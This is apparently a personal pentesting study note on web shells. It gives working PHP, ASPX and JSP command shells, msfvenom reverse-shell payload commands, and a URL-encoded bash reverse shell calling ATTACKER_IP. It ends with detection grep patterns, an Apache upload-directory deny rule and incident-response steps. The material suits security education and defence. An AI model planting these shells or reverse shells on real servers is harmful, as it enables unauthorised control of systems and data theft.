---
title: "Web Shells"
created: 2026-03-11
updated: 2026-12-25
type: technique
tags: [technique, exploitation, shells, web]
---

# Web Shells

A web shell is a script on a web server that runs operating system commands taken from HTTP requests and returns their output in the response. It uses the port that already serves the website, so it works even when a firewall blocks outbound connections. It can also be used to start a reverse shell.

---

## How It Works

Three conditions have to be met. If a web shell fails, check them one by one:

| Condition | Details |
|-----------|---------|
| **Write access** | An upload form, FTP, a network share or an admin panel that edits templates |
| **Reachable URL** | The file is inside the web root, and its URL is known |
| **Execution** | The server runs scripts with this extension: PHP, ASP.NET on IIS, JSP on Tomcat |

The procedure:

1. Upload a script in the language the server runs
2. Request it with the command in a parameter, for example `?cmd=id`
3. Read the output in the response

Commands run with the rights of the web server's account (`www-data`, `apache`, `iis apppool\defaultapppool`).

![You upload shell.php into the web root and request it with cmd=id. The web server hands it to PHP, PHP starts a system shell, and the output returns as a page.](../Attachments/figures/web-shell-request-flow.svg)

---

## PHP Web Shells

### One-liner

```php
<?php echo "<pre>" . shell_exec($_GET["cmd"]) . "</pre>"; ?>
```

Usage: `http://target/shell.php?cmd=whoami`

`<pre>` keeps the line breaks, which a browser would otherwise collapse. `shell_exec()` runs the command and returns stdout only. Add `2>&1` to the command (`%202%3E%261`) to see error messages too.

### Alternative PHP functions

| Function | Difference |
|----------|-----------|
| `shell_exec()` | Returns full output as a string |
| `exec()` | Returns only the last line of output. All lines go into the optional second argument |
| `system()` | Outputs directly, returns last line |
| `passthru()` | Outputs raw binary (good for downloading files) |
| `popen()`, `proc_open()` | Open a pipe to the process, which you read yourself |

If one function is listed in `disable_functions` in `php.ini`, try another. `php -i | grep disable_functions` or `phpinfo()` shows the list, and [[Chankro]] covers a bypass.

### PentestMonkey PHP reverse shell

This script opens a reverse shell when the page is requested, and takes no command parameter. Kali includes it at `/usr/share/webshells/php/php-reverse-shell.php`. Set your address and port before the upload:

```php
$ip = 'ATTACKER_IP';
$port = 4444;
```

Start the listener with `nc -lvnp 4444`, then request the page. The browser may keep loading while the shell is open.

The script starts `/bin/sh`, so it doesn't work on Windows. On a Windows target, use a command web shell to start PowerShell, see [[#Upgrading to a Full Shell]], or a payload from [[Msfvenom]].

---

## ASP / ASPX Web Shells (IIS / Windows)

### CMD execution (ASPX)

```aspx
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<pre><%
string cmd = Request["cmd"];
if (cmd != null) {
    Process p = new Process();
    p.StartInfo.FileName = "cmd.exe";
    p.StartInfo.Arguments = "/c " + cmd;
    p.StartInfo.RedirectStandardOutput = true;
    p.StartInfo.UseShellExecute = false;
    p.Start();
    Response.Write(p.StandardOutput.ReadToEnd());
}
%></pre>
```

Usage: `http://target/shell.aspx?cmd=whoami`

### Msfvenom ASPX shell

```bash
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=IP LPORT=4444 -f aspx -o shell.aspx
```

---

## JSP Web Shells (Tomcat / Java)

### Basic JSP shell

```jsp
<%@ page import="java.util.*,java.io.*"%>
<pre>
<%
String cmd = request.getParameter("cmd");
if (cmd != null) {
    Process p = Runtime.getRuntime().exec(cmd);
    BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
    String line;
    while ((line = br.readLine()) != null) out.println(line);
}
%>
</pre>
```

Usage: `http://target:8080/shell.jsp?cmd=id`

### WAR deployment (Tomcat Manager)

If you have Tomcat Manager credentials:

```bash
msfvenom -p java/meterpreter/reverse_tcp LHOST=IP LPORT=4444 -f war -o shell.war
```

Upload through `/manager/html`, then browse to `http://target:8080/shell/` to trigger.

---

## When It Doesn't Work

Tested with Apache 2.4 and PHP 8.3 on Ubuntu 24.04:

| What you see | Reason |
|--------------|--------|
| The page shows the source code | The server doesn't run this file. With the default settings `.php`, `.phtml` and `.phar` run, `.php5`, `.php.jpg` and `.txt` don't |
| `403` | A rule blocks the file or the directory. The upload worked, the place is wrong |
| `404` | The file was renamed or stored somewhere else |
| `500` | An error in the script. In PHP 8, a function from `disable_functions` ends it: `Call to undefined function shell_exec()` |
| An empty page | The command failed. Add `2>&1` to see its message |
| `cd /tmp` has no effect | Every request starts a new shell. Write `cd /tmp && ls` in one request |

---

## Upgrading to a Full Shell

Each request starts a new process that ends with the response. A web shell therefore doesn't support interactive programs, a persistent working directory or anything that needs a terminal. If the server can connect out, use the web shell to start a reverse shell:

```bash
# From a PHP web shell (Linux target)
http://target/shell.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/ATTACKER_IP/4444+0>%261'

# From a web shell (Windows target) — URL-encoded PowerShell reverse shell
http://target/shell.aspx?cmd=powershell+-e+<base64_encoded_reverse_shell>
```

URL-encode special characters (`&` → `%26`, space → `+` or `%20`, `>` → `%3e`). The `bash -c '...'` wrapper is needed because `shell_exec()` uses `/bin/sh`.

For PowerShell, `-e` takes Base64 of the command in **UTF-16LE**, not UTF-8:

```bash
echo -n 'whoami' | iconv -t UTF-16LE | base64 -w0      # dwBoAG8AYQBtAGkA
```

Base64 can contain `+`, which a URL turns into a space, so encode it as `%2B`.

---

## Kali's Built-in Web Shells

```bash
ls /usr/share/webshells/
# asp/   aspx/   cfm/   jsp/   laudanum/   perl/   php/
```

Key files:
- `php/php-reverse-shell.php` — full reverse shell
- `php/simple-backdoor.php` — one-liner cmd execution
- `aspx/cmdasp.aspx` — ASP.NET command shell with HTML form
- `jsp/cmdjsp.jsp` — JSP command shell

---

## Detection and Mitigation

- Store uploads outside the web root, or on a path where the server never runs scripts. Rename them, and allow only known extensions and content types.
- Run the web server as its own user with no write access to its code.
- Look for new or recently changed scripts, and for code that runs commands:

```bash
find /var/www -name '*.ph*' -ctime -7 -ls
grep -rnE '(shell_exec|passthru|system|proc_open|popen)\s*\(|eval\s*\(' /var/www --include='*.ph*'
```

- Switch off scripts in the upload directory. This Apache rule refused `.php`, `.phtml` and `.php.jpg` and still served pictures and text:

```apache
<Directory /var/www/html/uploads>
    AllowOverride None
    <FilesMatch "(?i)\.(php\d*|phtml|phar|pht)">
        Require all denied
    </FilesMatch>
</Directory>
```

`AllowOverride None` matters. Otherwise an uploaded `.htaccess` can switch the rule off again. Disabling only the PHP engine isn't sufficient either, because the server then returns the source code.

- Alert when the web server user starts a shell. This is technique **T1505.003** (Server Software Component: Web Shell) in MITRE ATT&CK.

### Responding to a Web Shell

The access log shows who used the web shell. With `GET`, every command appears in it:

```text
192.0.2.10 - - [25/Dec/2026:09:44:12 +0000] "GET /uploads/logo.php?cmd=pwd HTTP/1.1" 200 181
192.0.2.10 - - [25/Dec/2026:09:44:12 +0000] "POST /uploads/logo.php HTTP/1.1" 200 168
```

With `POST`, only the request is logged, not the command. Look for the access pattern instead: a script that no page links to, requested by only one or two addresses.

```bash
# Scripts and how many different addresses called them, rarest first
awk '$7 ~ /\.(php|phtml|phar)/ {split($7,p,"?"); if (!s[p[1] $1]++) n[p[1]]++}
     END {for (k in n) print n[k], k}' /var/log/apache2/access.log | sort -n | head
```

1. **Copy the file, the logs and the times first.** `stat` shows when it was created. Don't open it in the browser.
2. **Search the log around that time** for the request that uploaded it. This identifies the vulnerability that has to be fixed.
3. **Look for more.** Search by content, not by name, and check new accounts, jobs and [[systemd|services]]. Attackers often leave a second way in.
4. **Restore from a known good state** and change every password the web server could read, such as the one of the database.

---

## Related Notes

- [[Linux Logging]] — how far the logs can be trusted
- [[Shells and Listeners]] — catching reverse shells, stabilisation
- [[Msfvenom]] — generating web payloads (PHP, ASPX, WAR)
- [[Chankro]] — bypassing `disable_functions`

## References

- [MITRE ATT&CK: Web Shell (T1505.003)](https://attack.mitre.org/techniques/T1505/003/)
- [PHP manual: Program execution functions](https://www.php.net/manual/en/ref.exec.php)
- [Kali Tools: webshells](https://www.kali.org/tools/webshells/)
- Based on: TryHackMe, [*What the Shell?*](https://tryhackme.com/room/introtoshells)
